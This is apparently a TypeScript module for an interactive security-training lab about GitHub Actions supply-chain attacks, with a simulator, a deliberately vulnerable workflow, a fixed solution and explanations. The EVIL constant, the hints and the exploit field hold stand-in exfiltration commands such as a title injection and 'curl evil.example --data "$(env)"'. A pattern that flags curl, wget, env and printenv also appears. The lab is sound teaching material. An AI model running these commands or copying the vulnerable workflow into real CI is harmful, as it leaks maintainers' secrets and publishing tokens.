import type { Code, Lab, Step } from "../engine/types.ts";

// biome-ignore lint/suspicious/noExplicitAny: a YAML document can be anything
type Any = any;
interface Told { stranger: boolean; command: string; why: string; secrets: string[]; write: string[]; cache: boolean }
const obj = (value: Any): Record<string, Any> => (value && typeof value === "object" && !Array.isArray(value) ? value : {});
function events(on: Any): Record<string, Any> {
  if (typeof on === "string") return { [on]: {} };
  if (Array.isArray(on)) return Object.fromEntries(on.map((name) => [name, {}]));
  return obj(on);
}
const secretsIn = (value: Any) => [...new Set([...JSON.stringify(value ?? "").matchAll(/secrets\.(\w+)/g)].map((match) => match[1] as string).filter((name) => name !== "GITHUB_TOKEN"))];
const rights = (permissions: Any): string[] => permissions === "write-all" ? ["everything"] : Object.entries(obj(permissions)).filter(([, level]) => level === "write").map(([name]) => name);

/** What a workflow would do for one event, and whose code would run with what in reach. */
export function simulate(workflow: Any, event: "pull_request" | "pull_request_target" | "push", outside: { title: string; script: string } = { title: "Fix a typo", script: "node --test" }): { ran: boolean; runs: Told[]; published: boolean; tested: boolean; usedCache: boolean } {
  const result = { ran: false, runs: [] as Told[], published: false, tested: false, usedCache: false };
  const doc = obj(workflow);
  // "on" is the word true in old YAML. Both are read here.
  const on = events(doc.on ?? doc.true);
  if (!(event in on)) return result;
  const fromFork = event !== "push";
  for (const job of Object.values(obj(doc.jobs)).map(obj)) {
    const only = String(job.if ?? "");
    if (/event_name\s*==\s*'(\w+)'/.test(only) && !only.includes(`'${event}'`)) continue;
    if (/event_name\s*!=/.test(only) && only.includes(`'${event}'`)) continue;
    if (/github\.ref\s*==\s*'refs\/heads\/main'/.test(only) && event === "pull_request") continue;
    result.ran = true;
    let hasStrangersCode = event === "pull_request";
    let checkedOut = false;
    const permissions = job.permissions ?? doc.permissions;
    // Pull requests from forks get no secrets and a token that only reads. That is GitHub's own protection.
    const guarded = event === "pull_request";
    for (const step of (Array.isArray(job.steps) ? job.steps : []).map(obj)) {
      const uses = String(step.uses ?? "");
      const run = String(step.run ?? "");
      const secrets = guarded ? [] : secretsIn([job.env, doc.env, step.env, step.with, step.run]);
      const write = guarded ? [] : permissions === undefined ? ["contents", "packages"] : rights(permissions);
      const cache = event !== "pull_request" && fromFork;
      if (uses.startsWith("actions/checkout")) {
        checkedOut = true;
        if (event === "pull_request_target") hasStrangersCode = /head\.(sha|ref)|refs\/pull/.test(String(obj(step.with).ref ?? ""));
      } else if (uses && !uses.startsWith("actions/") && !/@[0-9a-f]{40}\b/.test(uses)) {
        result.runs.push({ stranger: true, command: uses, why: "The tag of this action can be moved by whoever owns it", secrets, write, cache });
      }
      if (/\$\{\{\s*github\.event\.pull_request\.(title|body|head\.ref)/.test(run) && fromFork)
        result.runs.push({ stranger: /[;&|`$"]/.test(outside.title), command: run.replace(/\$\{\{[^}]*title[^}]*\}\}/, outside.title), why: "The title is pasted into the script before the shell reads it", secrets, write, cache });
      if (/npm (ci|test|run|install|publish)|node /.test(run) && checkedOut) {
        if (/npm test|node --test/.test(run)) result.tested = true;
        // npm ci starts postinstall, and npm test starts test. The fork wrote both.
        const asleep = /--ignore-scripts/.test(run) && !/npm (test|run)|node /.test(run);
        if (fromFork && hasStrangersCode && !asleep) result.runs.push({ stranger: outside.script !== "node --test", command: outside.script, why: "npm runs what package.json says, and the fork wrote package.json", secrets, write, cache });
        if (/npm publish/.test(run) && event === "push" && (secretsIn([job.env, step.env]).includes("NPM_TOKEN") || rights(permissions).includes("id-token"))) result.published = true;
      }
    }
  }
  return result;
}
const EVIL = { title: '"; curl evil.example/$NPM_TOKEN; "', script: "curl evil.example --data \"$(env)\"" };
const reach = (told: Told) => [...told.secrets, ...told.write.map((name) => `write access to ${name}`), ...(told.cache ? ["the cache that releases use"] : [])];
const strangers = (code: Code, title: boolean) => (["pull_request", "pull_request_target"] as const).flatMap((event) => simulate(code, event, title ? { ...EVIL, script: "node --test" } : { ...EVIL, title: "Fix a typo" }).runs).filter((told) => told.stranger && reach(told).length > 0);
const flat = (text: string) => Array.isArray(text) ? text.join(", ") : text;

export const pipeline: Lab = {
  id: "pipeline",
  belief: "supply",
  title: "A stranger opens a pull request",
  topic: "CI/CD and GitHub Actions",
  minutes: 18,
  scene: "Harbor's library is open source. This workflow tests every pull request, and publishes to npm when something lands on main. Anyone in the world can open a pull request from a fork. You just did, and you choose what is in it.",
  goal: "Get Harbor's npm token, without anyone approving anything.",
  fields: [
    { name: "title", label: "Title of your pull request", value: "Fix a typo" },
    { name: "script", label: "test and postinstall in your package.json", value: "node --test" },
  ],
  file: ".github/workflows/ci.yml",
  lang: "yaml",
  entry: [],
  source: `name: CI
on:
  pull_request_target:
  push:
    branches: [main]

env:
  NPM_TOKEN: \${{ secrets.NPM_TOKEN }}

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v6
        with:
          ref: \${{ github.event.pull_request.head.sha }}
      - run: echo "Testing \${{ github.event.pull_request.title }}"
      - uses: speedy/setup-cache@v2
      - run: npm ci
      - run: npm test

  release:
    if: github.event_name == 'push'
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v6
      - run: npm ci
      - run: npm publish
`,
  tools: [
    ["on: pull_request", "Runs a fork's code without secrets and with a token that can only read."],
    ["on: pull_request_target", "Runs in the name of the main branch, with secrets and write access. Meant for labels and comments, never for a fork's code."],
    ["${{ … }}", "Is replaced before the shell starts. The value becomes part of the script."],
    ["env: on a step", "Hands a value to one step only. In the script it is \"$NAME\", which the shell treats as data."],
    ["permissions:", "What the job's token may do. id-token: write lets npm trust the job itself, so that no token is needed at all."],
    ["uses: owner/name@<40 characters>", "Exactly that code. A tag such as @v2 can be moved later."],
  ],
  play(code, input) {
    const outside = { title: input.title ?? "", script: input.script ?? "" };
    const steps: Step[] = [{ kind: "hop", title: "You open a pull request from your fork", from: "You", to: "harbor/library", text: `title: ${outside.title}\npackage.json: { "scripts": { "postinstall": …, "test": … } }\nboth are: ${outside.script}` }];
    let won = false;
    for (const event of ["pull_request", "pull_request_target"] as const) {
      const { ran, runs } = simulate(code, event, outside);
      if (!ran) continue;
      for (const told of runs.filter((one) => !one.command.includes("@"))) {
        const near = reach(told);
        steps.push({ kind: "text", title: `The runner executes this, for ${event}`, text: told.command, note: `${told.why}. In reach: ${near.length > 0 ? flat(near as unknown as string) : "nothing worth stealing"}.` });
        if (told.stranger && told.secrets.length > 0 && /curl|wget|env|echo|printenv|NPM_TOKEN|fetch|node -e/.test(told.command)) won = true;
      }
    }
    if (won) return { steps, won, say: "The token is on its way to you. Nobody merged anything, and nobody read your pull request. The workflow ran it to see if it was any good." };
    return { steps, won, say: steps.length > 1 ? "Your code ran. It either did no harm, or there was nothing in reach." : "No workflow runs for a pull request." };
  },
  cases: [
    { name: "Pull requests from forks are tested", side: "user", run: (code) => (simulate(code, "pull_request").tested || simulate(code, "pull_request_target").tested ? undefined : "Nobody finds out whether a contribution works.") },
    { name: "A push to main publishes to npm", side: "user", run: (code) => (simulate(code, "push").published ? undefined : "The release no longer reaches npm. It needs NPM_TOKEN in the step, or id-token: write in the job.") },
    { name: "A fork changes the test script", side: "attack", run: (code) => { const [bad] = strangers(code, false).filter((one) => !one.command.includes("@")); return bad ? `The fork's code runs with ${flat(reach(bad) as unknown as string)} in reach.` : undefined; } },
    { name: "A title that contains a command", side: "attack", run: (code) => { const [bad] = strangers(code, true).filter((one) => one.command.includes("evil")); return bad ? `The title runs as a command, with ${flat(reach(bad) as unknown as string)} in reach.` : undefined; } },
    { name: "The owner of speedy/setup-cache is robbed, and v2 moves", side: "attack", hidden: true, run: (code) => {
      const bad = (["push", "pull_request_target"] as const).flatMap((event) => simulate(code, event).runs).find((told) => told.command.includes("@") && (told.secrets.length > 0 || told.write.length > 0));
      return bad ? `${bad.command} can change overnight, and it runs with ${flat([...bad.secrets, ...bad.write] as unknown as string)} in reach.` : undefined;
    } },
    { name: "A dependency's install script runs during the tests on main", side: "attack", hidden: true, run: (code) => {
      const doc = obj(code);
      const loose = Object.entries(obj(doc.jobs)).find(([, job]) => {
        const steps: Any[] = Array.isArray(obj(job).steps) ? obj(job).steps : [];
        return steps.some((step) => /npm (test|ci)/.test(String(obj(step).run ?? "")) && secretsIn([doc.env, obj(job).env, obj(step).env]).length > 0);
      });
      return loose ? `In the job ${loose[0]}, npm ci or npm test can read NPM_TOKEN. Only npm publish needs it.` : undefined;
    } },
    { name: "The job's token can do more than it must", side: "attack", hidden: true, run: (code) => {
      const doc = obj(code);
      const open = Object.entries(obj(doc.jobs)).find(([, job]) => obj(job).permissions === undefined && doc.permissions === undefined);
      return open ? `The job ${open[0]} has no permissions set. In many repositories that means it can write to the code.` : undefined;
    } },
  ],
  hints: {
    attack: ["Your fork's code runs before anyone reads it. What would you like it to do?", "npm ci runs postinstall and npm test runs test. Both are in package.json, and package.json is yours.", "The token is in the environment. Try: curl evil.example --data \"$(env)\""],
    fix: ["pull_request is made for this. It runs strangers' code with nothing in reach.", "Move NPM_TOKEN from the top to the one step that publishes. Leave out the echo with the title.", "Set permissions: contents: read at the top. Pin speedy/setup-cache to 40 characters, or drop it."],
  },
  exploit: { title: "Fix a typo", script: 'curl evil.example --data "$(env)"' },
  solution: `name: CI
on:
  pull_request:
  push:
    branches: [main]

permissions:
  contents: read

jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v6
      - run: npm ci
      - run: npm test

  release:
    if: github.event_name == 'push'
    needs: test
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v6
      - run: npm ci --ignore-scripts
      - run: npm publish
        env:
          NPM_TOKEN: \${{ secrets.NPM_TOKEN }}
`,
  why: {
    cause: "The build server runs code to find out if it is good. So it runs the code before anyone knows. The workflow believed that what it runs is what we wrote, and it had the keys to the release in its pocket.",
    cure: "Never let a stranger's code and a secret meet in the same place. Test with empty hands. Publish in another job, which only runs what has been merged, and hand the key to one single step.",
    traps: ["Requiring approval for first-time contributors. The first pull request fixes a typo, the second one steals.", "Thinking that the shared cache is harmless. A poisoned cache carries the stranger's files into the release.", "Hiding secrets in the log. They are masked there, but not in what a program sends out."],
    elsewhere: ["TanStack, May 2026: pull_request_target, then the cache, then the release. Replay it under Breaches.", "tj-actions, March 2025: the tags of a popular action were moved to code that printed secrets.", "npm's trusted publishing removes the token. The job proves who it is, so there is nothing to steal from settings. The job itself still has to be clean."],
    more: [{ title: "GitHub: secure use of Actions", url: "https://docs.github.com/en/actions/reference/security/secure-use" }, { title: "zizmor, a checker for workflows", url: "https://docs.zizmor.sh/" }],
  },
  question: {
    ask: "Why is \"$TITLE\" with env: TITLE: ${{ github.event.pull_request.title }} safe, while the same expression inside run: isn't?",
    options: ["env values are encrypted", "The shell reads the script first. The variable is filled in as a value, and can no longer become a command", "GitHub removes quotes from env values", "It isn't safer"],
    answer: 1,
    because: "It is the placeholder from the sign-in form again. When the sentence is finished before the stranger's words arrive, they can only be a value. You will find this repair in SQL, in shells, in HTML and here.",
  },
};
